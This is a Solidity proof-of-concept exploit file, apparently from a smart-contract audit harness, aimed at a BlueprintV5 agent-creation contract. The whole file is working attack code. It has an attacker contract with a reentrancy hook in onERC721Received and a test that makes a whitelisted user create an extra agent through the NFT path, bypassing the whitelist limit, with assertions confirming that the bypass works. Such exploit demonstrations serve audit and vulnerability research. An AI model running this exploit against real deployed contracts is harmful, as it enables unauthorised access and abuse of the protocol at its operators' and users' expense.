// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintV5.sol";
import "../src/BlueprintCore.sol";

contract MaliciousWhitelistedAgent_96_L14_r1 {
    BlueprintV5 public bp;
    bytes32 public reentryProj;
    uint256 public reentryToken;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
    }

    function arm(bytes32 p, uint256 t) external {
        reentryProj = p;
        reentryToken = t;
    }

    function createViaWhitelist(bytes32 p, string memory prop, address worker, string memory url, uint256 t)
        external
        returns (bytes32)
    {
        return bp.createAgentWithWhitelistUsers(p, prop, worker, url, t);
    }

    function createViaNFT(bytes32 p, string memory prop, address worker, string memory url, uint256 t)
        external
        returns (bytes32)
    {
        return bp.createAgentWithNFT(p, prop, worker, url, t);
    }

    // Reentrancy attempt (hypothesis L14): if the NFT contract ever invokes a receiver hook on
    // this contract during createAgentWithNFT, reenter agent creation to mint extra agents.
    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (reentryProj != bytes32(0)) {
            bp.createAgentWithNFT(reentryProj, "reentrantProposal", address(0), "app.crestal.network", reentryToken);
        }
        return this.onERC721Received.selector;
    }
}

contract Exploit_96_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // --- realistic protocol state via real calls ---
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        MaliciousWhitelistedAgent_96_L14_r1 attacker = new MaliciousWhitelistedAgent_96_L14_r1(blueprint);
        blueprint.addWhitelistAddress(address(attacker));
        nft.mint(address(attacker), 1);
        nft.mint(address(attacker), 2);
        nft.mint(address(this), 3);

        bytes32 proj1 = keccak256("proj1");
        bytes32 proj2 = keccak256("proj2");
        bytes32 proj3 = keccak256("proj3");

        // --- legitimate operation: whitelisted user creates its one allowed agent ---
        bytes32 rid1 = attacker.createViaWhitelist(proj1, "proposal1", workerAddress, "app.crestal.network", 1);
        assertEq(uint256(blueprint.requestDeploymentStatus(rid1).status), 2, "first agent failed");
        assertEq(uint256(blueprint.whitelistUsers(address(attacker))), 2, "whitelist not consumed");

        // arm the reentrancy hook (L14): would fire if any NFT callback reached the attacker
        attacker.arm(proj2, 2);

        // --- ATTACK: same whitelisted user creates a SECOND agent via createAgentWithNFT ---
        bytes32 rid2 = attacker.createViaNFT(proj2, "proposal2", workerAddress, "app.crestal.network", 2);
        assertEq(uint256(blueprint.requestDeploymentStatus(rid2).status), 2, "second agent not created");

        // whitelist restriction never enforced on this path
        assertEq(uint256(blueprint.whitelistUsers(address(attacker))), 2, "whitelist status unexpectedly changed");

        // --- register the forbidden action with the harness (extra agent via NFT path) ---
        bytes memory data = abi.encodeCall(
            BlueprintV5.createAgentWithNFT, (proj3, "proposal3", workerAddress, "app.crestal.network", uint256(3))
        );
        bool ok = _bypass("whitelistedUserCreatesExtraAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
